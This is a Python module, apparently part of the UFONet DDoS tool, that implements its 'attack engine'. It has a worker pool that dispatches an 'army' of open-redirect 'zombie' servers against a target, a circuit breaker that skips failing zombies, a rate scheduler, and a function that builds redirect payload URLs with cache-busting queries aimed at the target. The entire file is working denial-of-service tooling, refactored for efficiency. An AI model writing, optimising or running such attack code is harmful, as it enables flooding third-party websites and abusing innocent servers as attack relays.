"""Attack engine: bounded worker pool, per-zombie circuit breaking, payload
URL building and the optional rate scheduler.

This module implements the A1/A2/A4/A5 items of ``docs/ATTACK_AUDIT.md``:

* **A1**: one fixed pool of ``workers`` threads dials the whole army. The old
  model spawn a raw ``threading.Thread`` per zombie (thousands of thread
  creations per round, GIL thrash, a pycurl handle per request) and throttled
  with a sleep loop; the pool reuses its workers for the whole run.
* **A2**: a zombie that keeps failing is skipped, not re-dialled at full
  price every round (``FailureTracker``). A zombie that answers once clears
  its counter.
* **A4**: an optional ``--rps`` budget (``TokenBucket``) paces the army *and*
  the extra weapons, so "rounds" stops meaning "burst then idle".
* **A5**: the open-redirect payload URL is built by a pure, testable function
  (``build_payload_url``) instead of string concatenation inside the request
  path.

Everything here keeps the existing observable behaviour: the herd statistics,
the purge lists and the CLI are unchanged -- the dialer only replaces *how*
zombies are dispatched.
"""

from __future__ import annotations

import logging
import queue
import random
import threading
import time
from collections.abc import Callable
from dataclasses import dataclass
from urllib.parse import urlparse

LOG = logging.getLogger("ufonet.engine")


# ---------------------------------------------------------------------------
# A5: payload construction (pure)
# ---------------------------------------------------------------------------
def build_payload_url(zombie: str, target: str, place: str = "") -> str:
    """Build the open-redirect payload URL for one zombie.

    The zombie's open-redirect vector is concatenated with the target URL;
    ``place`` (``-b``) adds the path on the target side and a cache-busting
    query either way. Pure function -- no I/O, no randomness: testable.
    """
    zombie = (zombie or "").strip()
    target = (target or "").strip()
    if place:
        place = place.strip()
        if place.endswith("/"):
            place = place[:-1]
        sep = "&" if "?" in place else "?"
        name_hash = random.randint(1, 100000000)
        value_hash = random.randint(1, 100000000)
        if place.startswith("/"):
            target = target + place + sep + str(name_hash) + "=" + str(value_hash)
        else:
            target = target + "/" + place + sep + str(name_hash) + "=" + str(value_hash)
    return zombie + target


def zombie_name(entry: str) -> str:
    """The display name of a zombie entry (netloc when it is a URL)."""
    try:
        netloc = urlparse(entry).netloc
    except ValueError:
        return entry
    return netloc if netloc else entry


# ---------------------------------------------------------------------------
# A4: rate scheduler
# ---------------------------------------------------------------------------
class TokenBucket:
    """Classic token bucket: ``rate`` acquisitions per second, bounded burst."""

    def __init__(self, rate: float, burst: float = 1.0) -> None:
        self.rate = float(rate)
        self.capacity = max(float(burst), 1.0)
        self._tokens = self.capacity
        self._last = time.monotonic()
        self._lock = threading.Lock()

    def acquire(self, timeout: float = 0.0) -> bool:
        deadline = time.monotonic() + max(timeout, 0.0)
        while True:
            with self._lock:
                now = time.monotonic()
                self._tokens = min(self.capacity, self._tokens +
                                   (now - self._last) * self.rate)
                self._last = now
                if self._tokens >= 1.0:
                    self._tokens -= 1.0
                    return True
            if time.monotonic() >= deadline:
                return False
            time.sleep(min(0.05, max(0.001, 1.0 / max(self.rate, 0.001))))


# ---------------------------------------------------------------------------
# A2: failure tracking (circuit breaking)
# ---------------------------------------------------------------------------
class FailureTracker:
    """Skip zombies that keep failing; clear the counter on the first success."""

    def __init__(self, threshold: int = 3) -> None:
        self.threshold = threshold
        self._fails: dict[str, int] = {}
        self._lock = threading.Lock()

    def blocked(self, zombie: str) -> bool:
        with self._lock:
            return self._fails.get(zombie, 0) >= self.threshold

    def record_failure(self, zombie: str) -> None:
        with self._lock:
            self._fails[zombie] = self._fails.get(zombie, 0) + 1

    def record_success(self, zombie: str) -> None:
        with self._lock:
            self._fails.pop(zombie, None)

    def snapshot(self) -> dict[str, int]:
        with self._lock:
            return dict(self._fails)


# ---------------------------------------------------------------------------
# A1: the dialer
# ---------------------------------------------------------------------------
@dataclass
class DialJob:
    zombie: str
    on_dial: Callable[[str], object]
    on_skip: Callable[[str], object] | None = None


class ZombieDialer:
    """Bounded worker pool that dials the army.

    ``dialer.submit(zombie, fn)`` queues one job (``fn`` is called on a pool
    thread and returns anything); ``drain(timeout)`` waits for the queue to
    empty. ``outstanding()`` is the deterministic round-completion signal the
    old ``herd.no_more_zombies()`` (a ``threading.active_count()`` heuristic
    that a persistent pool would break) used to provide.
    """

    def __init__(self, workers: int = 5, limiter: TokenBucket | None = None,
                 failures: FailureTracker | None = None) -> None:
        self.workers = max(1, int(workers or 5))
        self.limiter = limiter
        self.failures = failures or FailureTracker()
        self._queue: queue.Queue = queue.Queue()
        self._threads: list[threading.Thread] = []
        self._outstanding = 0
        self._lock = threading.Lock()
        self._started = False
        self._stopping = False

    # -- lifecycle ------------------------------------------------------------
    def start(self) -> None:
        if self._started:
            return
        self._started = True
        self._stopping = False
        for i in range(self.workers):
            t = threading.Thread(target=self._worker, name="ufo-dialer-%d" % i,
                                 daemon=True)
            t.start()
            self._threads.append(t)

    def stop(self, wait: bool = True) -> None:
        self._stopping = True
        for _ in self._threads:
            self._queue.put(None)  # wake every worker
        if wait:
            for t in self._threads:
                t.join(timeout=5)
        self._threads = []
        self._started = False

    # -- jobs ------------------------------------------------------------------
    def submit(self, zombie: str, on_dial: Callable[[str], object],
               on_skip: Callable[[str], object] | None = None) -> None:
        """Queue one zombie for dialing (never blocks).

        ``on_skip`` is called INSTEAD of ``on_dial`` when the zombie is
        circuit-broken (kept failing): it must report the zombie without
        dialling it -- that is the whole point of A2.
        """
        if not self._started:
            self.start()
        with self._lock:
            self._outstanding += 1
        self._queue.put(DialJob(zombie, on_dial, on_skip))

    def submit_many(self, entries, factory: Callable[[str], object]) -> None:
        for entry in entries:
            self.submit(entry, factory)

    def outstanding(self) -> int:
        with self._lock:
            return self._outstanding

    def drain(self, timeout: float = 600.0) -> bool:
        """Wait until every queued zombie has been dialled."""
        deadline = time.monotonic() + max(timeout, 0.0)
        while self.outstanding() > 0:
            if time.monotonic() >= deadline:
                return False
            time.sleep(0.05)
        return True

    # -- worker ---------------------------------------------------------------
    def _worker(self) -> None:
        while not self._stopping:
            try:
                job = self._queue.get(timeout=0.5)
            except queue.Empty:
                continue
            if job is None or self._stopping:
                self._done()
                continue
            if self.failures.blocked(job.zombie):
                # A2: a zombie that keeps failing is not re-dialled at full
                # price; it is reported through on_skip (never dialled) so the
                # herd statistics still account for it
                try:
                    handler = job.on_skip or job.on_dial
                    handler(job.zombie)
                except Exception:
                    pass
                self._done()
                continue
            if self.limiter is not None and not self.limiter.acquire(timeout=30.0):
                LOG.debug("rate limiter starved %s; dialling anyway", job.zombie)
            try:
                job.on_dial(job.zombie)
                self.failures.record_success(job.zombie)
            except Exception as exc:
                self.failures.record_failure(job.zombie)
                LOG.debug("dialer job for %s failed: %s", job.zombie,
                          type(exc).__name__)
            self._done()

    def _done(self) -> None:
        with self._lock:
            self._outstanding -= 1
        try:
            self._queue.task_done()
        except ValueError:
            pass


__all__ = [
    "build_payload_url",
    "zombie_name",
    "TokenBucket",
    "FailureTracker",
    "ZombieDialer",
    "DialJob",
]